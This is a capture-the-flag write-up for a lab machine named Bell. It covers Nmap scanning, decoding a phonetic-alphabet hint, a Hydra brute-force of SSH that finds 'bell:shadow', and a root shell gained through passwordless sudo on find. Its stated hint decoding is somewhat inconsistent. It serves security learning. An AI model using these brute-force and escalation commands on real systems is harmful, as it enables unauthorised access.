BELL – Cybersecurity Lab

** Overview **

Bell is a hands-on Linux penetration testing lab focused on network enumeration, web application analysis, SSH password auditing, Linux privilege enumeration, and privilege escalation through misconfigured sudo permissions.

The objective was to identify exposed network services, investigate a CTF landing page, decode a hidden username using the NATO phonetic alphabet, discover valid SSH credentials using Hydra, establish remote SSH access, enumerate SUID binaries and sudo permissions, exploit an unrestricted `find` command using GTFOBins, obtain root access, and retrieve the final flag.

** Objectives **

- Identify open ports and running services.
- Perform full TCP port scanning using Nmap.
- Enumerate SSH and HTTP services.
- Investigate the web application landing page.
- Analyze hidden information within the webpage.
- Decode a username using the NATO phonetic alphabet.
- Identify the username `bell`.
- Perform SSH password auditing using Hydra.
- Discover valid SSH credentials.
- Establish SSH access to the target machine.
- Enumerate Linux SUID binaries.
- Investigate passwordless sudo permissions.
- Identify unrestricted sudo access to `/usr/bin/find`.
- Research the privilege escalation technique using GTFOBins.
- Exploit the `find` command to obtain a root shell.
- Verify root access.
- Locate and retrieve the final flag.

** Lab Information **

| Detail | Information |
| ------------------- | -------------------------------- |
| Machine Name | Bell |
| Hostname | Ian |
| Target IP | `10.0.0.113` |
| Operating System | Ubuntu 14.04.5 LTS |
| Kernel | Linux 4.4.0-31-generic |
| Architecture | i686 |
| Domain | N/A |
| Initial Credentials | `bell:shadow` |
| Initial Access | SSH |
| Compromised User | `bell` |
| Final Access | `root` |
| Open Ports | 22, 80 |
| Main Services | SSH, HTTP |
| Privilege Escalation | Sudo misconfiguration |
| Vulnerable Binary | `/usr/bin/find` |
| Final Flag Location | `/home/bell/userflag.txt` (as indicated by the report's home-directory listing) |

** Tools Used **

Nmap – Network and port scanning
Hydra – SSH password auditing
RockYou Wordlist – Password dictionary
SSH – Remote system access
Linux find – SUID enumeration and privilege escalation
Sudo – Privilege enumeration
GTFOBins – Linux binary exploitation reference
Linux Commands – User, filesystem, and permission enumeration

** Methodology **

1. Network Enumeration – Nmap

Performed a full TCP port scan against the target machine to identify open ports and running services.

nmap 10.0.0.113 -p-
<img width="1088" height="396" alt="Screenshot 2026-10-12 181152" src="https://github.com/user-attachments/assets/2ba27156-3fca-4511-af00-2dfc5715b945" />

The scan identified two open ports.

**Open ports identified:**

| Port | Service |
| ---- | ------- |
| 22 | SSH |
| 80 | HTTP |

The results confirmed that the target was running SSH and HTTP services.

The web application running on port 80 was selected for further investigation.

2. Web Application Enumeration

Accessed the target through the browser:

http://10.0.0.113

The webpage displayed a CTF landing page with the following heading:

Welcome to IB Series 1

The page also contained a hint box displaying an encoded string:

BRAVOECHOLIMAMLIMA
<img width="1919" height="964" alt="Screenshot 2026-10-12 181041" src="https://github.com/user-attachments/assets/31d1f83c-7324-4898-a38d-b999ebbfdfe6" />


The hint suggested that the string should be interpreted using the NATO phonetic alphabet.

3. Username Discovery – NATO Phonetic Alphabet

Investigated the encoded string displayed on the webpage.

The hint referenced NATO phonetic alphabet words, including:

- Bravo
- Echo
- Lima
- Mike

According to the report, decoding the hint revealed the username:

bell

This username was used during the subsequent SSH authentication testing.

4. SSH Password Auditing – Hydra

With the username identified, performed SSH password auditing using Hydra.

Used the RockYou wordlist to test candidate passwords against the SSH service.

hydra -l bell -P rockyou.txt -e nsr ssh://10.0.0.113
<img width="1249" height="194" alt="Screenshot 2026-12-15 104929" src="https://github.com/user-attachments/assets/cbf06d58-f6af-4033-99f7-35b62db3eb79" />

**Command breakdown:**

| Option | Description |
| ------ | -------------------------------- |
| `-l bell` | Specifies the username |
| `-P rockyou.txt` | Specifies the password wordlist |
| `-e nsr` | Tests additional password variations |
| `ssh://10.0.0.113` | Specifies the SSH target |

Hydra successfully identified a valid password.

**Discovered credentials:**

Username: bell
Password: shadow

The credentials were subsequently used to establish SSH access.

5. SSH Authentication – Initial Access

Connected to the target machine using the discovered credentials.

ssh bell@10.0.0.113
<img width="1249" height="844" alt="Screenshot 2026-12-15 105120" src="https://github.com/user-attachments/assets/4c3cb05a-99bc-4e5b-8624-a71e4a425c19" />

Provided the discovered password when prompted:

shadow

The SSH authentication was successful.

The login banner confirmed the following system information:

Ubuntu 14.04.5 LTS
Linux 4.4.0-31-generic

Successfully obtained an interactive shell on the target machine.

6. Linux Privilege Enumeration – SUID Binaries

After obtaining SSH access, investigated SUID binaries to identify potentially misconfigured executables.

Executed:

find / -perm -u=s 2>/dev/null
<img width="669" height="573" alt="Screenshot 2026-10-12 181823" src="https://github.com/user-attachments/assets/1f8a1637-e565-4ee1-bec7-809029342d37" />

**Command breakdown:**

| Option | Description |
| ------ | -------------------------------- |
| `find /` | Searches the filesystem |
| `-perm -u=s` | Identifies files with the SUID permission |
| `2>/dev/null` | Suppresses permission-denied errors |

This command was used to enumerate SUID-enabled executables across the target filesystem.

7. Sudo Privilege Enumeration

Investigated the sudo permissions assigned to the `bell` user.

Executed:

sudo -l

The output revealed that the user could execute the following binary with root privileges without requiring a password:

(ALL) NOPASSWD: /usr/bin/find
<img width="1467" height="217" alt="Screenshot 2026-10-12 181250" src="https://github.com/user-attachments/assets/1a4760bd-8860-459f-a007-4ebc56718bf2" />

**Important Finding:**

The `bell` user had unrestricted sudo access to the Linux `find` command.

This was identified as a privilege escalation opportunity because `find` supports command execution through its `-exec` option.

8. Privilege Escalation Research – GTFOBins

Investigated the security implications of running `find` with elevated privileges.

Used GTFOBins as a reference to understand how the `find` executable could be abused when permitted through sudo.

The GTFOBins documentation demonstrated that `find` can execute an interactive shell using its `-exec` functionality.

**Identified binary:**

/usr/bin/find
<img width="1037" height="506" alt="Screenshot 2026-10-12 181338" src="https://github.com/user-attachments/assets/e64d69b0-e5b2-436f-ac1a-5705253910ae" />

**Identified weakness:**

Unrestricted passwordless sudo execution of `find`.

The configuration allowed the `bell` user to execute commands with root privileges through the vulnerable binary.

9. Privilege Escalation – find Command

Used the identified sudo misconfiguration to execute an interactive shell with root privileges.

Executed:

sudo find . -exec /bin/sh \; -quit
<img width="675" height="93" alt="image" src="https://github.com/user-attachments/assets/332defb7-a7f6-40c5-b007-5a5734dabbdc" />

**Command breakdown:**

| Component | Description |
| --------- | -------------------------------- |
| `sudo` | Executes the command with elevated privileges |
| `find .` | Searches the current directory |
| `-exec` | Executes an external command |
| `/bin/sh` | Starts a shell |
| `\;` | Terminates the execution expression |
| `-quit` | Stops the find operation after execution |

The command successfully spawned a shell running with root privileges.

### 10. Root Access Verification

Verified the current user identity:
whoami

**Output:**

root

The output confirmed successful privilege escalation.

The `bell` user had successfully obtained root-level access through the unrestricted sudo permission assigned to `/usr/bin/find`.

<badge color="success">Root access successful</badge>

11. Post-Exploitation – Filesystem Enumeration

After obtaining root access, listed the contents of the current user's home directory.

ls

The directory listing revealed the following files:

```text
author
passwd
passwd.1
userflag.txt
```

The file `userflag.txt` was identified as the flag file.

### 12. Final Flag Retrieval

Read the contents of the flag file:

```bash
cat userflag.txt
```

**Final Flag:**

```text
f4e690f638c01bd8a19fb1349d40519c
```

Successfully retrieved the final flag and completed the Bell penetration testing lab.

** Key Skills Demonstrated **

- Network Enumeration
- Nmap Full TCP Port Scanning
- SSH Service Enumeration
- Web Application Enumeration
- CTF Hint Analysis
- NATO Phonetic Alphabet Decoding
- Username Discovery
- Hydra
- SSH Password Auditing
- RockYou Wordlist
- Linux Authentication
- SSH Remote Access
- Linux User Enumeration
- SUID Permission Enumeration
- Sudo Permission Analysis
- GTFOBins Research
- Linux Binary Misconfiguration Analysis
- find Command Exploitation
- Linux Privilege Escalation
- Root Access Verification
- Linux Post-Exploitation
- Flag Discovery
- Security Documentation

Aspiring Cybersecurity Professional | VAPT | Linux Security | Windows Security
